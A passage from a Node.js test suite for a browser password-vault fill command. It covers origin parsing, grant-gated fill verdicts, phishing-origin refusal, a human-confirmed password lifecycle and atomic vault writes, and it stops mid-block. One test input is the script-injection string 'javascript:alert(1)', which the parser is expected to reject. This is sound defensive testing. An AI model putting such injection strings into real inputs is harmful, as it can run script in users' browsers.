#!/usr/bin/env node
// WEB LOGINS — r22 PIVOT («agent locates, hub fills»):
//   vibespace-browser fill <@ref|selector> --vault [new:]<entry>/<field> [--generate] [--user <name>]
//
// FAST tier (< 3 s): pure 3-slot human-only rules + vault-engine batch/tmp pins + fake-kernel primitive leg
// (real vault-engine + real browser-logins + real browser-dialogs + real routes/browser + real routes/vault +
// shipped vibespace-browser CLI) + zero-secret/zero-digest sweep + 3 named RED mutants + PIN G safe guards.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { createRequire } from 'node:module';
import { scratch, freePort, deadPort, anchored } from './scratch.mjs';
import { mutantCopies, copiesCensus } from './mutant-copy.mjs';
import { startFakeKernel } from './fixtures/fake-kernel.mjs';
import { runR28LoginNails } from './fixtures/r28-login-nails.mjs';
import { runR29LoginNails } from './fixtures/r29-login-nails.mjs';
import { runR30LoginNails } from './fixtures/r30-login-nails.mjs';
import { markTimedOut } from './lib/timed-out.mjs';
import { verdictOf, gateOf } from './lib/check.mjs';
import { endAndRemove } from './lib/folder-end.mjs';   // r18421: the folder goes once nothing is owed to it
// B-21cc (the coordinator's r2491): a vault fill acts on the session's CURRENT tab, which the keeper reads from the session's own
// `tab list` (the row marked active). These worlds have no driver session, so each watch made here gets a keeper whose
// `currentTabOf` answers the tab that watch's scene made current (`noteActiveTab`, on the watch or through the route), and refuses
// by name when none was made current — never a guess. Every other keeper member is the world's own.
function withCurrentTab(DmMod) {
  return { ...DmMod, create(opts = {}) {
    const cur = new Map();
    const k0 = opts.keeper || null;
    const keeper = k0 ? Object.assign({}, k0, { currentTabOf: async ({ profileId = '', browserKey = '' } = {}) => { const id = cur.get(String(profileId || '') + '|' + String(browserKey || '')); return id ? { ok: true, targetId: id } : { ok: false, code: 'current_tab_unreadable', error: 'VibeSpace could not read which tab this conversation is on (this world made none current) — nothing was filled; try again' }; } }) : k0;
    const d = DmMod.create({ ...opts, keeper });
    const n0 = d.noteActiveTab;
    if (typeof n0 === 'function') d.noteActiveTab = (t, id) => { if (t && id) cur.set(String(t.profileId || '') + '|' + String(t.browserKey || ''), String(id)); return n0(t, id); };
    return d;
  } };
}

const require = createRequire(import.meta.url);
const REPO = path.resolve(new URL('..', import.meta.url).pathname);
const express = require(path.join(REPO, 'node_modules/express'));
const BL = require(path.join(REPO, 'src/browser-login.js'));
const BM = require(path.join(REPO, 'src/browser-mediation.js'));
const BV = require(path.join(REPO, 'src/browser-verbs.js'));
const VE = require(path.join(REPO, 'src/server/vault-engine.js'));
const GS = require(path.join(REPO, 'src/server/grants-store.js'));
const BK = require(path.join(REPO, 'src/server/browser-keeper.js'));
const Lm = require(path.join(REPO, 'src/server/browser-logins.js'));
const Dm = require(path.join(REPO, 'src/server/browser-dialogs.js'));
const LF = (() => { try { return require(path.join(REPO, 'src/server/browser-login-fill.js')); } catch { return null; } })();
// THE FLAKE CENSUS, ROUND 2 (主开发 r4456, lane bl-loop-b): a mutant's red that waited a CLOCK for its own CDP effect waits for the
// effect itself (at the kernel, at the watch) under a generous bound; a bound that runs out is SAID by the tree's one mark
// (scripts/lib/timed-out.mjs) on its own line right above the judge, which reads as before. heldSends(): the tree's own socket with
// the named methods HELD off the wire until release() — the late thing, held at will
const WSClient = require(path.join(REPO, 'node_modules/ws')).WebSocket;
const untilFact = async (read, what, ms = 15000) => { const t0 = Date.now(); for (;;) { const v = await read(); if (v) return v; if (Date.now() - t0 > ms) return markTimedOut(v, ms, what); await new Promise((r) => setTimeout(r, 5)); } };   // (a read may be async: it is awaited)
// a Fetch mode call that takes a tab OFF the credential patterns (a Fetch.disable, or an enable of Document requests only): the
// relaxed mode of mutant 10 and the fence lift's own sync of mutant 14 — no mode a fill puts on (all requests) is one (主开发 r4600's should)
const fetchOffCred = (c) => !!c && (c.method === 'Fetch.disable' || (c.method === 'Fetch.enable' && Array.isArray(c.params && c.params.patterns) && c.params.patterns.length > 0 && c.params.patterns.every((pt) => pt && pt.resourceType === 'Document')));
function heldSends(methods) {
  const held = []; let holding = false;
  class HeldWS extends WSClient {
    send(d, ...a) { let j = null; try { j = JSON.parse(String(d)); } catch { /* not a call */ } const m = j && j.method; if (holding && methods.includes(m)) { held.push({ method: m, params: j.params || {}, go: () => super.send(d, ...a) }); return undefined; } return super.send(d, ...a); }
  }
  return { Impl: HeldWS, held, hold() { holding = true; }, release() { holding = false; for (const h of held.splice(0)) h.go(); } };
}
const Rm = require(path.join(REPO, 'src/routes/browser.js'));
const VRm = require(path.join(REPO, 'src/routes/vault.js'));

let pass = 0, fail = 0;
const ok = (c, label, detail) => { if (typeof c !== 'boolean') throw new TypeError(`ok: its condition is a ${typeof c}, not a boolean — the arguments are swapped, or a value stands where a comparison belongs`);
  if (c) { pass++; console.log('  ✓ ' + label); }
  else { fail++; console.error('  ✗ ' + label + (detail !== undefined ? '\n      ' + (typeof detail === 'string' ? detail : JSON.stringify(detail)) : '')); }
  return !!c;
};
// B-0d3e: a red control's product edit, its anchor judged BY NAME — any count but one (for 'all' / 'join' / 'first' or a /g
// anchor: none) is a red row of this suite's own check naming the anchor and the file; the copy is then built as before (nothing
// crashes). 'first' = an anchor the product holds more than once today: the first one is patched, as it always was
function editAnchor(text, from, to, file, mode = 'one') {
  const t = String(text), re = from instanceof RegExp, many = mode !== 'one' || (re && from.global);
  const n = re ? [...t.matchAll(new RegExp(from.source, from.flags.replace(/[gy]/g, '') + 'g'))].length : t.split(String(from)).length - 1;
  if (many ? n === 0 : n !== 1) { const shown = re ? String(from) : JSON.stringify(String(from)).slice(0, 100); ok(false, `ANCHOR (${file}): ${shown} — found ${n} times, ${many ? 'at least one' : 'one'} meant: the copy is not the control it says`); }
  return mode === 'join' ? t.split(from).join(to) : mode === 'all' ? t.replaceAll(from, to) : t.replace(from, to);
}
const eq = (a, b, label) => ok(JSON.stringify(a) === JSON.stringify(b), label, { got: a, want: b });
const quiet = { log() {}, warn() {}, error() {} };
const stubLoginChannel = ({ mediated = false, proxy = true, ephemeral = false, remote = false, external = false, remoteSession = false, hasCdp = true, label = 'ShopProfile', action = 'fill' } = {}) =>
  BM.loginFillChannelVerdict(
    BM.leaseRoadVerdict({ mediated, proxy, ephemeral: Boolean(ephemeral), external: Boolean(external), remoteSession: Boolean(remoteSession), paired: Boolean(remote) && !external, agent: true }),
    { proxy, external, remote, remoteSession: Boolean(remoteSession), hasCdp, usableProfiles: proxy ? [label] : [], profileLabel: label, action },
  );

function spawnNailChild(scriptRel) {
  const cleanChildEnv = Object.fromEntries(
    Object.entries(process.env).filter(([k]) => !k.startsWith('VIBESPACE_') && !k.startsWith('AGENT_BROWSER_')),
  );
  cleanChildEnv.VIBESPACE_SKIP_AGENT_HOOKS = '1';
  cleanChildEnv.VS_NO_REAL_CLI = '1';
  return new Promise((resolve) => {
    const ch = spawn(process.execPath, [path.join(REPO, scriptRel), `--repo=${REPO}`], {
      cwd: REPO,
      env: cleanChildEnv,
    });
    let out = '';
    ch.stdout.on('data', (d) => { out += d; });
    ch.stderr.on('data', (d) => { out += d; });
    const tm = setTimeout(() => { try { ch.kill('SIGKILL'); } catch {} }, 30_000);
    ch.on('close', (status) => {
      clearTimeout(tm);
      resolve({ scriptRel, status, out });
    });
  });
}

function replayNailChild(res, fallbackFn) {
  void fallbackFn;
  let seen = 0;
  for (const line of String(res.out || '').split('\n')) {
    if (line.startsWith('⑨ ') || line.startsWith('⑩ ')) {
      console.log(line);
      continue;
    }
    if (line.startsWith('[PASS] ')) {
      seen++;
      ok(true, line.slice('[PASS] '.length));
    } else if (line.startsWith('[FAIL] ')) {
      seen++;
      const rest = line.slice('[FAIL] '.length);
      const arrow = rest.indexOf(' -> ');
      if (arrow >= 0) ok(false, rest.slice(0, arrow), rest.slice(arrow + 4));
      else ok(false, rest);
    }
  }
  if (seen === 0 || (res.status !== 0 && fail === 0)) {
    ok(false, `${res.scriptRel} exited cleanly with checks`, { status: res.status, seen, tail: String(res.out || '').slice(-1500) });
  }
}

// ⑤ (the eighteen named RED mutants, the round-24 proofs, the round-28 / 29 / 30 nails and their two children) RUNS IN THE HEAVY TWIN
// scripts/test-browser-login-reds.mjs (B-7e49, lane bl-tests-a, 主开发 r6517), moved there verbatim; §T below pins it.

const secretNeedles = (v) => {
  if (!v) return [];
  const b = Buffer.isBuffer(v) ? v : Buffer.from(String(v), 'utf8');
  const raw = b.toString('utf8');
  const d256 = crypto.createHash('sha256').update(b).digest();
  const d1 = crypto.createHash('sha1').update(b).digest();
  const d512 = crypto.createHash('sha512').update(b).digest();
  return [
    raw, JSON.stringify(raw).slice(1, -1), encodeURIComponent(raw),
    b.toString('hex'), b.toString('base64'), b.toString('base64url'),
    d256.toString('hex'), d256.toString('hex').toUpperCase(), d256.toString('base64'), d256.toString('base64url'),
    d1.toString('hex'), d1.toString('hex').toUpperCase(), d1.toString('base64'), d1.toString('base64url'),
    d512.toString('hex'), d512.toString('hex').toUpperCase(), d512.toString('base64'), d512.toString('base64url'),
  ].filter((x) => x && x.length >= 6);
};

const walkFiles = (dir) => {
  if (!fs.existsSync(dir)) return [];
  return fs.readdirSync(dir, { withFileTypes: true }).flatMap((e) => {
    const p = path.join(dir, e.name);
    return e.isDirectory() ? walkFiles(p) : e.isFile() ? [p] : [];
  });
};

// ═══ ① PURE SPEC PARSER, ORIGINS & FILL VERDICT ═══════════════════════════════════════════════════════════════════
console.log('① PURE src/browser-login.js: names, origins, --vault <entry>/<field> parser & fillVerdict');
{
  ok(BL.entryName('https://Shop.Example.test:443/login', 'Alice') === 'web-login:https://shop.example.test#alice', 'entryName normalizes origin + lowercases user');
  eq(BL.parseName('web-login:https://shop.example.test:8443#alice'), { origin: 'https://shop.example.test:8443', user: 'alice' }, 'parseName keeps non-default port');
  const dynPortA = await deadPort();
  const dynPortB = await deadPort();
  ok(gateOf(BL.secureOrigin('https://shop.example.test')) && gateOf(BL.secureOrigin(`http://127.0.0.1:${dynPortA}`)) && gateOf(BL.secureOrigin(`http://localhost:${dynPortB}`)) && !BL.secureOrigin('http://shop.example.test'), 'secureOrigin admits https and localhost http only');

  const hasSpecParser = ok(typeof BL.parseVaultFillSpec === 'function' && verdictOf(Array.isArray(BL.VAULT_FIELDS)), 'r22 exports parseVaultFillSpec + VAULT_FIELDS');
  if (hasSpecParser) {
    eq(BL.VAULT_FIELDS, ['user', 'password', 'previous', 'pending', 'otp'], 'VAULT_FIELDS = [user, password, previous, pending, otp]');
    const s1 = BL.parseVaultFillSpec('shop.example.test#alice/password');
    ok(gateOf(s1.ok) && !s1.isNew && s1.origin === 'https://shop.example.test' && s1.user === 'alice' && s1.field === 'password', 'parseVaultFillSpec parses <site>#<user>/password', s1);
    const s2 = BL.parseVaultFillSpec('new:shop.example.test#bob/password', { generate: true });
    ok(gateOf(s2.ok) && gateOf(s2.isNew) && s2.origin === 'https://shop.example.test' && s2.user === 'bob' && s2.generate === true, 'parseVaultFillSpec parses new:<site>#<user>/password --generate', s2);
    const s3 = BL.parseVaultFillSpec('new:shop.example.test/password', { generate: true, user: 'carol' });
    ok(gateOf(s3.ok) && gateOf(s3.isNew) && s3.user === 'carol', 'parseVaultFillSpec accepts --user <name> with new:<site>/password --generate', s3);
    const badField = BL.parseVaultFillSpec('shop.example.test/secret');
    ok(!badField.ok && badField.code === 'bad_request', 'unknown field refused bad_request', badField);
    const newNoGen = BL.parseVaultFillSpec('new:shop.example.test#bob/password', { generate: false });
    ok(!newNoGen.ok && verdictOf(/vibespace-vault request/.test(newNoGen.error)), 'new: without --generate refuses and points to vibespace-vault request', newNoGen);
    const genUser = BL.parseVaultFillSpec('shop.example.test#alice/user', { generate: true });
    ok(!genUser.ok && genUser.code === 'bad_request', '--generate on /user refused bad_request', genUser);

    // m4: bare `localhost:<port>`, `app.localhost:<port>`, and `host:<port>` shorthands resolve cleanly (never misread as URL scheme)
    const lhTab = `http://localhost:${dynPortB}`;
    const lh1 = BL.parseVaultFillSpec(`localhost:${dynPortB}#bob/password`, { tabOrigin: lhTab });
    const lh2 = BL.parseVaultFillSpec(`new:localhost:${dynPortB}#bob/password`, { generate: true, tabOrigin: lhTab });
    const lh3 = BL.parseVaultFillSpec(`localhost:${dynPortB}#bob/password`, { tabOrigin: '' });
    const lhSub = BL.parseVaultFillSpec(`app.localhost:${dynPortB}#bob/password`, { tabOrigin: `http://app.localhost:${dynPortB}` });
    const hpHttps = BL.parseVaultFillSpec('shop.example.test:8443#bob/password', { tabOrigin: 'https://shop.example.test:8443' });
    const jsBad = BL.parseVaultFillSpec('javascript:alert(1)#bob/password', { tabOrigin: lhTab });
    const mailBad = BL.parseVaultFillSpec('mailto:bob@example.com#bob/password', { tabOrigin: lhTab });
    const ftpBad = BL.parseVaultFillSpec('ftp://files.example.test#bob/password', { tabOrigin: lhTab });
    const ftpOrigin = BL.originOf('ftp://files.example.test/pub');
    ok(gateOf(lh1.ok) && lh1.origin === lhTab
      && gateOf(lh2.ok) && gateOf(lh2.isNew) && lh2.origin === lhTab
      && gateOf(lh3.ok) && lh3.origin === `https://localhost:${dynPortB}`
      && gateOf(lhSub.ok) && lhSub.origin === `http://app.localhost:${dynPortB}`
      && gateOf(hpHttps.ok) && hpHttps.origin === 'https://shop.example.test:8443'
      && !jsBad.ok && jsBad.code === 'login_bad_origin'
      && !mailBad.ok && mailBad.code === 'login_bad_origin'
      && !ftpBad.ok && ftpBad.code === 'login_bad_origin' && ftpOrigin === null,
      'm4: bare localhost:<port>, app.localhost:<port>, and host:<port> shorthands parse cleanly while ftp://, javascript:, and mailto: reject login_bad_origin',
      { lh1, lh2, lh3, lhSub, hpHttps, jsBad, mailBad, ftpBad, ftpOrigin });

    const entries = [
      { name: 'web-login:https://shop.example.test#alice', origin: 'https://shop.example.test', user: 'alice', owner: null },
      { name: 'web-login:https://shop.example.test#bob', origin: 'https://shop.example.test', user: 'bob', owner: null },
      { name: 'web-login:https://shop.example.test#own1', origin: 'https://shop.example.test', user: 'own1', owner: 'conv-own' },
    ];
    const allowAlice = (r) => (r === 'https://shop.example.test#alice' ? [{ door: 'browser-login', resource: r, to: [{ kind: 'conversation', key: 'conv-1' }], except: [] }] : []);
    const allowAliceAndBob = (r) => ((r === 'https://shop.example.test#alice' || r === 'https://shop.example.test#bob')
      ? [{ door: 'browser-login', resource: r, to: [{ kind: 'conversation', key: 'conv-1' }], except: [] }]
      : []);
    const allowSite = (r) => (r === 'https://shop.example.test#*' ? [{ door: 'browser-login', resource: r, to: [{ kind: 'conversation', key: 'conv-1' }], except: [] }] : []);
    const siteSpec = BL.parseVaultFillSpec('shop.example.test/password');
    ok(BL.fillVerdict({ tabOrigin: 'https://shop.example.test', inFrame: true, spec: s1, entries, grantRows: allowAlice, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' }).code === 'login_in_frame', 'fillVerdict: inFrame => login_in_frame');
    ok(BL.fillVerdict({ tabOrigin: 'https://evil.example.test', spec: s1, entries, grantRows: allowAlice, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' }).code === 'login_phishing', 'fillVerdict: mismatched tabOrigin => login_phishing');
    ok(BL.fillVerdict({ tabOrigin: 'https://evil.example.test', inFrame: true, spec: s1, entries: [], grantRows: () => [], facts: {}, vaultState: 'locked' }).code === 'vault_locked',
      'M1 gate order: fillVerdict checks vault_locked BEFORE entry, grant, tabOrigin, and inFrame');
    ok(BL.fillVerdict({ tabOrigin: 'https://evil.example.test', inFrame: true, spec: BL.parseVaultFillSpec('shop.example.test#nobody/password'), entries, grantRows: allowSite, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' }).code === 'login_no_entry',
      'M1 gate order: fillVerdict checks entry & grant BEFORE tabOrigin and inFrame');
    const singleAdmitted = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: siteSpec, entries, grantRows: allowAlice, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' });
    const ambPartial = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: siteSpec, entries, grantRows: allowAliceAndBob, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' });
    const ambUngranted = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: siteSpec, entries, grantRows: () => [], facts: { conversationKeys: ['conv-stranger'] }, vaultState: 'unlocked' });
    const probeRealUser = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: BL.parseVaultFillSpec('shop.example.test#bob/password'), entries, grantRows: allowAlice, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' });
    const probeGhostUser = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: BL.parseVaultFillSpec('shop.example.test#nobody/password'), entries, grantRows: allowAlice, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' });
    ok(gateOf(singleAdmitted.ok) && singleAdmitted.user === 'alice'
      && ambPartial.code === 'login_ambiguous' && gateOf(ambPartial.error.includes('2 logins match')) && gateOf(ambPartial.error.includes('alice, bob')) && !ambPartial.error.includes('own1'),
      'fillVerdict (m7 + r25 grant-first): single granted account resolves cleanly without leaking ungranted accounts; multiple granted accounts list ONLY admitted accounts & count (never own1)',
      { singleAdmitted, ambPartial });
    ok(ambUngranted.code === 'login_not_granted' && ambUngranted.name === undefined
      && !ambUngranted.error.includes('alice') && !ambUngranted.error.includes('bob') && !ambUngranted.error.includes('own1') && !/\b[23]\b/.test(ambUngranted.error)
      && gateOf(/Use for…/.test(ambUngranted.error))
      && probeRealUser.code === 'login_not_granted' && probeGhostUser.code === 'login_not_granted'
      && probeRealUser.error === probeGhostUser.error && probeRealUser.name === undefined && probeGhostUser.name === undefined,
      'fillVerdict (r25 grant-first): ungranted caller gets login_not_granted naming ONLY origin (0 usernames, 0 counts, no name, no #user enumeration oracle)',
      { ambUngranted, probeRealUser, probeGhostUser });
    const noEntry = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: BL.parseVaultFillSpec('shop.example.test#nobody/password'), entries, grantRows: allowSite, facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' });
    ok(noEntry.code === 'login_no_entry' && verdictOf(/vibespace-vault request/.test(noEntry.error)), 'fillVerdict: missing entry => login_no_entry naming vibespace-vault request', noEntry);
    ok(BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: s1, entries, grantRows: () => [], facts: { conversationKeys: ['conv-1'] }, vaultState: 'unlocked' }).code === 'login_not_granted', 'fillVerdict: ungranted => login_not_granted');
    ok(verdictOf(BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: BL.parseVaultFillSpec('shop.example.test#own1/password'), entries, grantRows: () => [], facts: { conversationKeys: ['conv-other'] }, owners: ['conv-own'], vaultState: 'unlocked' }).ok), 'fillVerdict: caller-owned entry needs no grant');
    ok(BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: s1, entries, grantRows: allowAlice, facts: { conversationKeys: ['conv-1'] }, vaultState: 'locked' }).code === 'vault_locked', 'fillVerdict: locked vault => vault_locked');
  }
}

// ═══ ② PURE 3-SLOT HUMAN-ONLY LIFECYCLE (RULING 1) & DEFAULT-ONLY GENERATOR (RULING 5) ═══════════════════════════
console.log('② PURE 3-slot human-only lifecycle («只有人能转正», zero clock promotion/deletion, 7d single reminder) + 24-char generator');
{
  const has3Slot = ok(
    typeof BL.newRecord === 'function'
      && typeof BL.mintChangeRecord === 'function'
      && typeof BL.confirmPendingRecord === 'function'
      && typeof BL.discardPendingRecord === 'function'
      && typeof BL.shouldRemindPending === 'function'
      && typeof BL.pendingRemindKey === 'function'
      && verdictOf(Array.isArray(BL.PENDING_KINDS)),
    'r22 exports 3-slot human-only record functions + 7-day reminder helpers',
  );
  if (has3Slot) {
    const T0 = 1_700_000_000_000;
    const DAY = 86_400_000;
    let i = 0;
    const g = BL.generatePassword(() => Buffer.from([(i = (i + 37) & 0xff)]));
    ok(gateOf(g.ok) && g.password.length === 24 && BL.GENERATED_LEN === 24 && verdictOf(BL.CLASSES.every((cls) => [...g.password].some((ch) => cls.includes(ch)))),
      'generatePassword: default-only 24-char password with all 4 character classes', g);

    const reg = BL.newRecord({
      origin: 'https://shop.example.test', username: 'bob', password: g.password,
      source: 'vault-minted', pending: 'register',
      conversation: 'Chat', now: T0, rev: 1, entryGen: 'lg-abcdef012345',
    });
    ok(gateOf(reg) && reg.current === null && reg.previous === null && gateOf(reg.pending) && reg.pending.kind === 'register' && reg.pending.password === g.password,
      'newRecord(pending:"register"): current=null, previous=null, pending={kind:"register"}');

    // Clock invariance: even 365 days later, re-reading NEVER promotes pending -> current!
    const reg365 = BL.recordOf(BL.textOf(reg));
    ok(reg365?.current === null && reg365?.pending?.kind === 'register' && !BL.shouldRemindPending(reg, T0 + 6 * DAY) && verdictOf(BL.shouldRemindPending(reg, T0 + 7 * DAY)),
      'RULING 1: pending never auto-promotes with time; shouldRemindPending is false at +6d and true at +7d');
    const remKey = BL.pendingRemindKey('web-login:https://shop.example.test#bob', reg);
    ok(typeof remKey === 'string' && gateOf(remKey.includes('web-login:https://shop.example.test#bob\u00001\u0000register\u0000'))
      && !BL.shouldRemindPending(reg, T0 + 8 * DAY, { alreadyReminded: true })
      && !BL.shouldRemindPending(reg, T0 + 365 * DAY, { alreadyReminded: true })
      && JSON.stringify(BL.recordOf(reg)) === JSON.stringify(reg),
      'RULING 1 + r27: pendingRemindKey tracks external one-shot reminder without mutating the login record (+8d, +365d stay false)');

    // Discard on unconfirmed register drops the entry
    const discReg = BL.discardPendingRecord(reg);
    ok(gateOf(discReg?.ok) && discReg.dropEntry === true && discReg.record === null, 'RULING 1: discardPendingRecord on unconfirmed register => dropEntry:true');

    // Human Confirm promotes pending -> current (rev++)
    const conf1Res = BL.confirmPendingRecord(reg, { now: T0 + 1000 });
    const conf1 = conf1Res?.record || null;
    ok(Boolean(conf1Res?.ok && conf1?.rev === 2 && conf1?.current?.password === g.password && conf1?.pending === null && conf1?.previous === null),
      'RULING 1: confirmPendingRecord promotes register pending -> current, rev=2');

    // Candidate change -> Discard keeps current intact; second change -> Confirm rotates old current -> previous
    const cand1 = 'CandOne!2345678901234567';
    const chg1Res = conf1 ? BL.mintChangeRecord(conf1, cand1, { now: T0 + 2000 }) : null;
    const chg1 = chg1Res?.record || null;
    ok(Boolean(chg1Res?.ok && chg1?.rev === 3 && chg1?.current?.password === g.password && chg1?.pending?.kind === 'change' && chg1?.pending?.password === cand1),
      'mintChangeRecord keeps current and stages pending:"change"');
    const dupChg = chg1 ? BL.mintChangeRecord(chg1, 'Another!2345678901234567', { now: T0 + 2500 }) : null;
    ok(Boolean(dupChg && !dupChg.ok && dupChg.code === 'login_pending_exists'), 'mintChangeRecord refuses second pending candidate [login_pending_exists]');
    const discChg = chg1 ? BL.discardPendingRecord(chg1) : null;
    ok(Boolean(discChg?.ok && discChg.dropEntry === false && discChg.record?.rev === 4 && discChg.record?.current?.password === g.password && discChg.record?.pending === null),
      'RULING 1: discardPendingRecord on change clears pending and keeps current intact');

    const cand2 = 'CandTwo!2345678901234567';
    const chg2 = discChg?.record ? BL.mintChangeRecord(discChg.record, cand2, { now: T0 + 3000 })?.record : null;
    const conf2 = chg2 ? BL.confirmPendingRecord(chg2, { now: T0 + 4000 })?.record : null;
    ok(Boolean(conf2?.rev === 6 && conf2?.current?.password === cand2 && conf2?.previous?.password === g.password && conf2?.pending === null),
      'RULING 1: confirmPendingRecord on change promotes pending -> current and rotates old current -> previous');

    // Third rotation replaces previous (earlier previous dropped); previous is never deleted by clock even at +365d
    const cand3 = 'CandThr!2345678901234567';
    const chg3 = conf2 ? BL.mintChangeRecord(conf2, cand3, { now: T0 + 5000 })?.record : null;
    const conf3 = chg3 ? BL.confirmPendingRecord(chg3, { now: T0 + 365 * DAY })?.record : null;
    const conf3Reread = conf3 ? BL.recordOf(BL.textOf(conf3)) : null;
    ok(Boolean(conf3?.current?.password === cand3 && conf3?.previous?.password === cand2 && conf3Reread?.previous?.password === cand2),
      'RULING 1: previous is never deleted by clock and is replaced only on the next Confirm rotation');

    const pub = conf3 ? BL.publicOf(conf3, { name: 'web-login:https://shop.example.test#bob' }) : null;
    const pubJson = JSON.stringify(pub);
    ok(Boolean(pub && pub.rev === conf3.rev && pub.hasCurrent === true && pub.hasPrevious === true && pub.pending === null && ![g.password, cand1, cand2, cand3].some((s) => pubJson.includes(s))),
      'publicOf exposes rev + slot booleans only and zero passwords');

    // Legacy .378 5-shape upgrade compatibility (no rev, no entryGen, legacy `password` / `previous` / `pending` strings)
    const leg1 = BL.recordOf(JSON.stringify({ v: 1, origin: 'https://shop.example.test', username: 'l1', password: 'LegacyPw1!abcdefgh', source: 'owner', createdAt: T0, updatedAt: T0 }));
    const leg2 = BL.recordOf(JSON.stringify({ v: 1, origin: 'https://shop.example.test', username: 'l2', password: 'LegacyCur2!abcdefg', previous: { password: 'LegacyOld2!abcdefg', replacedAt: T0 - 1000 }, source: 'owner', createdAt: T0 - 2000, updatedAt: T0 }));
    const leg3 = BL.recordOf(JSON.stringify({ v: 1, origin: 'https://shop.example.test', username: 'l3', password: 'LegacyCand3!abcdef', previous: { password: 'LegacyCur3!abcdefg', replacedAt: T0 }, pending: 'change', source: 'vault-minted', createdAt: T0 - 5000, updatedAt: T0 }));
    const leg4 = BL.recordOf(JSON.stringify({ v: 1, origin: 'https://shop.example.test', username: 'l4', password: 'LegacyReg4!abcdefg', pending: 'register', source: 'vault-minted', createdAt: T0, updatedAt: T0 }));
    const leg5 = BL.recordOf(JSON.stringify({ v: 1, origin: 'https://shop.example.test', username: 'l5', password: 'LegacyAgent5!abcde', totpName: 'totp-l5', source: 'agent-typed', createdAt: T0, updatedAt: T0 }));
    ok(Boolean(
      [leg1, leg2, leg3, leg4, leg5].every((l) => l?.schema === 2 && JSON.stringify(BL.recordOf(l)) === JSON.stringify(l))
      && leg1?.current?.password === 'LegacyPw1!abcdefgh' && leg1.pending === null && leg1.rev === 1
      && leg2?.current?.password === 'LegacyCur2!abcdefg' && leg2?.previous?.password === 'LegacyOld2!abcdefg'
      && leg3?.current?.password === 'LegacyCand3!abcdef' && leg3?.previous?.password === 'LegacyCur3!abcdefg' && leg3?.pending === null
      && leg4?.current === null && leg4?.pending?.kind === 'register' && leg4?.pending?.password === 'LegacyReg4!abcdefg'
      && leg5?.current?.password === 'LegacyAgent5!abcde' && leg5.totpName === 'totp-l5'
    ), 'legacy .356-.390 5 record shapes upgrade losslessly to canonical schema:2, recordOf(recordOf(x))===recordOf(x), and .390 pending:change fills candidate');
  }
}

// ═══ ③ VAULT-ENGINE BATCH WRITE (afterCommit + PIN F on tmpfs & ext4) & STALE TMP SWEEP ════════════════════════════
console.log('③ vault-engine: batchRecordWrite (afterCommit + PIN F renameCount/tmpOpenCount on tmpfs & ext4) & sweepStaleVaultTmp');
{
  const runPinFLeg = async (rootDir, fsLabel) => {
    fs.rmSync(rootDir, { recursive: true, force: true });
    fs.mkdirSync(rootDir, { recursive: true });
    try {
      const staleTmp = path.join(rootDir, 'vault.json.tmp-999999999-deadbeef');
      fs.writeFileSync(staleTmp, '{"partial":true}', { mode: 0o600 });
      const eng = VE.create({ dataDir: rootDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
      if (fsLabel === 'tmpfs') ok(!fs.existsSync(staleTmp), 'sweepStaleVaultTmp removes orphan vault.json.tmp-<deadPid>-* on boot');
      await eng.setup('VaultPass!r22#Batch');

      const hasBatch = fsLabel === 'tmpfs'
        ? ok(typeof eng.batchRecordWrite === 'function' && typeof eng.loginRevFloor === 'function', 'vault-engine exports batchRecordWrite + loginRevFloor')
        : (typeof eng.batchRecordWrite === 'function' && typeof eng.loginRevFloor === 'function');
      if (hasBatch) {
        let renameCount = 0, tmpOpenCount = 0;
        const origRename = fs.renameSync, origOpen = fs.openSync;
        fs.renameSync = function (...args) {
          if (String(args[1] || '').endsWith('vault.json')) renameCount++;
          return origRename.apply(this, args);
        };
        fs.openSync = function (...args) {
          if (String(args[0] || '').includes('vault.json.tmp-') && args[1] === 'wx') tmpOpenCount++;
          return origOpen.apply(this, args);
        };
        let committed = 0;
        try {
          eng.batchRecordWrite((afterCommit) => {
            eng.secretPut('web-login:https://a.example.test#u1', '{"v":1,"rev":3}', { kind: 'owner', rev: 3 });
            eng.secretPut('web-login:https://b.example.test#u2', '{"v":1,"rev":5}', { kind: 'owner', rev: 5 });
            eng.secretDrop('web-login:https://b.example.test#u2');
            afterCommit(() => { committed++; });
            if (fsLabel === 'tmpfs') ok(committed === 0, 'afterCommit does not fire before vault.json atomic rename');
          });
        } finally {
          fs.renameSync = origRename;
          fs.openSync = origOpen;
        }
        const namesRow = (eng.secretNames() || []).find((s) => s.name === 'web-login:https://a.example.test#u1');
        ok(renameCount === 1 && tmpOpenCount === 1 && committed === 1 && eng.loginRevFloor() === 5 && namesRow?.rev === 3,
          `PIN F (${fsLabel}) + L2: batchRecordWrite coalesces N writes into renameCount===1 & tmpOpenCount===1 (syscall counters only), advances loginRevFloor, exposes secretNames().rev===3, and runs afterCommit once`,
          { fsLabel, renameCount, tmpOpenCount, committed, floor: eng.loginRevFloor(), namesRev: namesRow?.rev });

        if (fsLabel === 'tmpfs') {
          let abortedCommit = 0, threw = false;
          try {
            eng.batchRecordWrite((afterCommit) => {
              eng.secretPut('web-login:https://c.example.test#u3', '{"v":1}', { kind: 'owner', rev: 2 });
              afterCommit(() => { abortedCommit++; });
              throw new Error('simulated failure');
            });
          } catch { threw = true; }
          ok(gateOf(threw) && abortedCommit === 0 && !eng.hasEntry('web-login:https://c.example.test#u3'),
            'batchRecordWrite rolls back in-memory record and suppresses afterCommit on throw');
        }
      }
      eng.close();
    } finally {
